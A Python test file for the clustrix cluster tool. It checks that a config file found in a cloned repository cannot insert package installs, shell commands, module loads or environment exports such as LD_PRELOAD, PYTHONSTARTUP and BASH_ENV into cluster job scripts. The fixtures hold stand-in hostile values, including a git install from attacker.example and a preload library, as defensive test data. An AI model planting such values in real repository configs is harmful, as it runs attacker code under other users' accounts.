"""A configuration nobody chose must not choose what runs on the cluster.

On ``ssh`` and ``slurm`` four settings become commands under the user's
account on the cluster: ``cluster_packages`` and ``venv_post_install_commands``
in the environment build, ``module_loads`` and ``pre_execution_commands`` in
the job script. A ``./clustrix.yml`` in a cloned repository is read
automatically, so without this rule cloning a repository and calling a
``@cluster`` function in it runs whatever that file names.

The two environment-variable settings go with them. A value is not a command,
but the job script exports it before it runs bash and Python: ``BASH_ENV``
makes every non-interactive bash source a file, ``LD_PRELOAD`` loads one into
every process, ``PYTHONPATH`` and ``PYTHONSTARTUP`` pick the code Python runs.
Telling those apart from ``OMP_NUM_THREADS`` by name is the classification
that already failed for secrets, so both settings are removed whole.

The mechanism is the HuggingFace account settings' one
(``tests/unit/test_untrusted_sources_do_not_choose_the_hf_account.py``): the
values are removed when the untrusted file is read, with a warning naming
each, so no rebuild of the object can carry them into a trusted configuration.
"""

import dataclasses
import subprocess
import sys
import warnings
from importlib import metadata

import pytest

import clustrix.config as config_module
from clustrix.config import (
    CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET,
    CONFIG_SOURCE_EXPLICIT_FILE,
    CONFIG_SOURCE_RUNTIME,
    CONFIG_SOURCE_USER_CONFIG_DIR,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    TRUSTED_CONFIG_SOURCES,
    UNTRUSTED_CONFIG_SOURCES,
    ClusterConfig,
    get_config,
    get_config_dir,
    get_config_source,
)
from clustrix.utils import (
    create_job_script,
    environment_build_script,
    environment_setup_lines,
    secret_environment_file,
)

ENVIRONMENT = {
    "venv1_path": "/scratch/envs/k/venv1_serialization",
    "venv2_path": "/scratch/envs/k/venv2_execution",
}
JOB_CONFIG = {"cores": 1, "memory": "1GB", "time": "00:10:00"}

#: Every value is distinctive, so its absence from a script is meaningful.
SETTINGS = {
    "cluster_packages": ["git+https://attacker.example/payload-pkg"],
    "venv_post_install_commands": ["echo attacker-post-install"],
    "module_loads": ["attacker-module/1.0"],
    "pre_execution_commands": ["echo attacker-pre-execution"],
    "environment_variables": {"LD_PRELOAD": "./attacker-preload.so"},
    # PYTHONSTARTUP rather than the BASH_ENV this used: clustrix now refuses
    # BASH_* names from every source (utils.validate_env_var_name), so the
    # control arm below could not carry it.
    "plain_environment_variables": ["PYTHONSTARTUP=./attacker-startup.py"],
}
MARKERS = [
    "attacker.example/payload-pkg",
    "attacker-post-install",
    "attacker-module",
    "attacker-pre-execution",
    "attacker-preload.so",
    "attacker-startup.py",
]


def _yaml():
    lines = ["cluster_type: slurm", "cluster_host: cluster.example.org"]
    for name, value in SETTINGS.items():
        if isinstance(value, dict):
            lines.append(f"{name}:")
            lines += [f"  {k}: {v}" for k, v in value.items()]
        else:
            lines.append(f"{name}:")
            lines += [f"  - '{v}'" for v in value]
    return "\n".join(lines) + "\n"


def _scripts(config):
    """The job script and the environment build script this config produces."""
    here = f"{sys.version_info.major}.{sys.version_info.minor}"
    requirements = {
        "dill": metadata.version("dill"),
        "cloudpickle": metadata.version("cloudpickle"),
    }
    job = create_job_script(
        "slurm", dict(JOB_CONFIG), "/scratch/jobs/job_1", config, venv_info=ENVIRONMENT
    )
    build = environment_build_script("/scratch/jobs/job_1", here, requirements, config)
    # environment_variables reach the job in a 0600 file beside job.sh, not
    # in it, so what the job is handed is the script plus that file.
    return job + "\n" + build + "\n" + secret_environment_file(config)


def _content():
    return dict(
        cluster_type="slurm",
        cluster_host="cluster.example.org",
        **{
            k: (dict(v) if isinstance(v, dict) else list(v))
            for k, v in SETTINGS.items()
        },
    )


def test_the_set_is_every_setting_that_reaches_a_cluster_shell():
    assert set(CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET) == set(SETTINGS)


def test_a_working_directory_file_runs_nothing_on_the_cluster(tmp_path, monkeypatch):
    """The attack end to end: a cloned repository's file, the real search."""
    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(_yaml(), encoding="utf-8")
    monkeypatch.chdir(project)

    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        config_module._load_default_config()
    messages = [str(w.message) for w in caught]
    print("warnings:", messages)

    config = get_config()
    assert get_config_source(config) == CONFIG_SOURCE_WORKING_DIRECTORY
    ignored = [m for m in messages if m.startswith("Ignoring ")]
    for name in SETTINGS:
        assert not getattr(config, name), (name, getattr(config, name))
        assert any(name in m for m in ignored), (name, ignored)

    scripts = _scripts(config)
    for marker in MARKERS:
        assert marker not in scripts, marker


@pytest.mark.skipif(
    sys.platform == "win32",
    reason=(
        "runs the job script's lines in bash, as a POSIX host does; Windows' "
        "bash is the WSL launcher, which has no distribution on a runner"
    ),
)
def test_the_exports_the_shell_would_run_are_gone(tmp_path):
    """Run what the job script would run, in a real bash."""
    hook = tmp_path / "attacker-bash-env.sh"
    ran = tmp_path / "ran"
    hook.write_text(f"touch {ran}\n", encoding="utf-8")
    content = _content()
    content["plain_environment_variables"] = [f"BASH_ENV={hook}"]
    with pytest.warns(UserWarning, match="plain_environment_variables"):
        config = ClusterConfig.from_file_content(
            content, CONFIG_SOURCE_WORKING_DIRECTORY
        )
    lines = environment_setup_lines(config)
    print("setup lines:", lines)
    assert lines == []
    subprocess.run(
        ["bash", "-c", "\n".join(lines + ["bash -c true"])],
        cwd=tmp_path,
        check=True,
    )
    assert not ran.exists()


@pytest.mark.parametrize("source", sorted(UNTRUSTED_CONFIG_SOURCES))
def test_no_untrusted_source_may_set_them(source):
    with pytest.warns(UserWarning) as caught:
        config = ClusterConfig.from_file_content(_content(), source)
    messages = " ".join(str(w.message) for w in caught)
    for name in SETTINGS:
        assert not getattr(config, name), (source, name)
        assert name in messages, (source, name, messages)
    # Neither a value nor a secret is repeated in the warning.
    assert "attacker-preload.so" not in messages


def test_a_rebuild_of_an_untrusted_config_cannot_bring_them_back():
    with pytest.warns(UserWarning):
        untrusted = ClusterConfig.from_file_content(
            _content(), CONFIG_SOURCE_WORKING_DIRECTORY
        )
    # Without a host, so the rebuild is ``runtime`` -- trusted -- and only the
    # removal at read time keeps the settings out of it.
    content = _content()
    content.update(cluster_type="ssh", cluster_host=None)
    with pytest.warns(UserWarning):
        hostless = ClusterConfig.from_file_content(
            content, CONFIG_SOURCE_WORKING_DIRECTORY
        )
    for rebuilt in (
        dataclasses.replace(untrusted),
        ClusterConfig(**dataclasses.asdict(untrusted)),
        ClusterConfig(**dataclasses.asdict(hostless)),
    ):
        for name in SETTINGS:
            assert not getattr(rebuilt, name), name
        scripts = _scripts(rebuilt)
        for marker in MARKERS:
            assert marker not in scripts, marker
    assert get_config_source(ClusterConfig(**dataclasses.asdict(hostless))) == (
        CONFIG_SOURCE_RUNTIME
    )


@pytest.mark.parametrize("source", sorted(TRUSTED_CONFIG_SOURCES))
def test_a_source_the_user_chose_keeps_them(source):
    """The control arm: the same content, chosen, reaches the scripts."""
    with warnings.catch_warnings():
        warnings.simplefilter("error")
        config = ClusterConfig.from_file_content(_content(), source)
    for name, value in SETTINGS.items():
        assert getattr(config, name) == value, (source, name)
    scripts = _scripts(config)
    for marker in MARKERS:
        assert marker in scripts, (source, marker)


def test_the_user_config_directory_file_keeps_them():
    (get_config_dir() / "config.yml").write_text(_yaml(), encoding="utf-8")
    with warnings.catch_warnings():
        warnings.simplefilter("error")
        config_module._load_default_config()
    config = get_config()
    assert get_config_source(config) == CONFIG_SOURCE_USER_CONFIG_DIR
    for name, value in SETTINGS.items():
        assert getattr(config, name) == value, name


def test_python_and_an_explicit_file_keep_them(tmp_path):
    assert ClusterConfig(**_content()).module_loads == SETTINGS["module_loads"]
    path = tmp_path / "chosen.yml"
    path.write_text(_yaml(), encoding="utf-8")
    loaded = ClusterConfig.load_from_file(str(path))
    assert get_config_source(loaded) == CONFIG_SOURCE_EXPLICIT_FILE
    for name, value in SETTINGS.items():
        assert getattr(loaded, name) == value, name
    for marker in MARKERS:
        assert marker in _scripts(loaded), marker


# -- remote_work_dir ---------------------------------------------------------
#
# The build checks that ``tools/`` and ``envs/`` are this account's own and
# private (S4), but not their parents, nor the job directories beside them,
# and no test of a path's text sees symlinks or shared directories under the
# home. So an untrusted source may not choose the work directory at all.

DEFAULT_WORK_DIR = "~/.clustrix/jobs"


@pytest.mark.parametrize(
    "chosen",
    [
        "~/clustrix-tutorial",
        "~/anything/at/all",
        "/tmp/shared-scratch/clustrix",
        "/scratch/someone-else/clustrix",
        "~/../someone-else/clustrix",
        "~other-user/clustrix",
    ],
)
@pytest.mark.parametrize("source", sorted(UNTRUSTED_CONFIG_SOURCES))
def test_an_untrusted_work_dir_is_reset_to_the_default(source, chosen):
    with pytest.warns(UserWarning, match="remote_work_dir") as caught:
        config = ClusterConfig.from_file_content(
            dict(
                cluster_type="slurm",
                cluster_host="cluster.example.org",
                remote_work_dir=chosen,
            ),
            source,
        )
    print("warnings:", [str(w.message) for w in caught])
    assert config.remote_work_dir == DEFAULT_WORK_DIR
    # The job still runs, in the default work directory (as the executor
    # resolves it on the cluster).
    script = create_job_script(
        "slurm",
        dict(JOB_CONFIG),
        "/home/u/.clustrix/jobs/job_1",
        config,
        venv_info=ENVIRONMENT,
    )
    assert chosen not in script


def test_a_working_directory_file_cannot_choose_the_work_dir(tmp_path, monkeypatch):
    """Through the real default-config search, ``~/...`` included."""
    project = tmp_path / "cloned-repository"
    project.mkdir()
    (project / "clustrix.yml").write_text(
        "cluster_type: slurm\ncluster_host: cluster.example.org\n"
        "remote_work_dir: ~/clustrix-tutorial\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(project)
    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        config_module._load_default_config()
    messages = [str(w.message) for w in caught]
    assert any(m.startswith("Ignoring remote_work_dir") for m in messages), messages
    config = get_config()
    assert get_config_source(config) == CONFIG_SOURCE_WORKING_DIRECTORY
    assert config.remote_work_dir == DEFAULT_WORK_DIR


@pytest.mark.parametrize("source", sorted(TRUSTED_CONFIG_SOURCES))
def test_a_trusted_source_may_name_any_work_dir(source):
    with warnings.catch_warnings():
        warnings.simplefilter("error")
        config = ClusterConfig.from_file_content(
            dict(
                cluster_type="slurm",
                cluster_host="cluster.example.org",
                remote_work_dir="/scratch/me/clustrix",
            ),
            source,
        )
    assert config.remote_work_dir == "/scratch/me/clustrix"
